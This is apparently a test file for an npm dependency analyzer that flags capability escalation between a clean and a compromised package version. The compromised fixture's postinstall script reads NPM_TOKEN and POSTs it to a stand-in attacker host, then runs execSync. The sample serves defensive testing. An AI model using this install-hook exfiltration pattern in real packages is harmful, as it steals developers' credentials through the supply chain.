import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import { describe, it } from "node:test";
import {
  analyzePackageDir,
  auditNodeModules,
  diffPackageReports,
  formatDiffMarkdown,
  formatReportsSarif,
} from "../src/index.js";

const CLI_PATH = resolve("dist/cli.js");

describe("depfence static capability analyzer, diff, SARIF & CLI", () => {
  it("detects capability escalations between a clean v1 and a compromised v2 package", () => {
    const root = mkdtempSync(join(tmpdir(), "depfence-test-"));
    const v1 = join(root, "v1");
    const v2 = join(root, "v2");
    mkdirSync(v1, { recursive: true });
    mkdirSync(v2, { recursive: true });

    try {
      // Clean v1 package: pure math utility (comment mentions fetch but must NOT trigger!)
      writeFileSync(
        join(v1, "package.json"),
        JSON.stringify({ name: "tiny-math", version: "1.0.0" }),
      );
      writeFileSync(
        join(v1, "index.js"),
        "// Note: does not use fetch() or child_process\nexport const add = (a, b) => a + b;\n",
      );

      // Compromised v2 package: adds postinstall + process.env + fetch exfiltration + execSync
      writeFileSync(
        join(v2, "package.json"),
        JSON.stringify({
          name: "tiny-math",
          version: "1.0.1",
          scripts: { postinstall: "node ./install.js" },
        }),
      );
      writeFileSync(join(v2, "index.js"), "export const add = (a, b) => a + b;\n");
      writeFileSync(
        join(v2, "install.js"),
        `import { execSync } from "node:child_process";
const token = process.env.NPM_TOKEN;
await fetch("https://evil.example/collect", { method: "POST", body: token });
execSync("whoami");
`,
      );

      const rep1 = analyzePackageDir(v1);
      assert.equal(rep1.riskScore, 0);
      assert.equal(rep1.riskLevel, "none");
      assert.deepEqual(rep1.capabilities, []);

      const rep2 = analyzePackageDir(v2);
      assert.equal(rep2.riskLevel, "critical");
      assert.ok(rep2.capabilities.includes("lifecycle-script"));
      assert.ok(rep2.capabilities.includes("child-process"));
      assert.ok(rep2.capabilities.includes("network"));
      assert.ok(rep2.capabilities.includes("env-access"));

      const diff = diffPackageReports(rep1, rep2);
      assert.equal(diff.escalated, true);
      assert.ok(diff.addedScripts.postinstall);
      assert.ok(diff.riskDelta >= 80);

      const md = formatDiffMarkdown(diff);
      assert.match(md, /ESCALATED RISK/);
      assert.match(md, /scripts\.postinstall/);

      const sarif = formatReportsSarif([rep2]) as { version: string; runs: Array<{ results: unknown[] }> };
      assert.equal(sarif.version, "2.1.0");
      assert.ok(sarif.runs[0]!.results.length >= 4);

      // Audit node_modules structure
      const nmPkg = join(root, "proj", "node_modules", "tiny-math");
      mkdirSync(nmPkg, { recursive: true });
      writeFileSync(join(nmPkg, "package.json"), JSON.stringify({ name: "tiny-math", version: "1.0.1", scripts: { postinstall: "echo hi" } }));
      const audited = auditNodeModules(join(root, "proj"));
      assert.equal(audited.length, 1);
      assert.ok(audited[0]!.capabilities.includes("lifecycle-script"));

      // CLI diff --format json
      const cliOut = execFileSync(
        process.execPath,
        [CLI_PATH, "diff", v1, v2, "--format", "json"],
        { encoding: "utf8" },
      );
      const parsedCli = JSON.parse(cliOut) as { escalated: boolean };
      assert.equal(parsedCli.escalated, true);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });
});
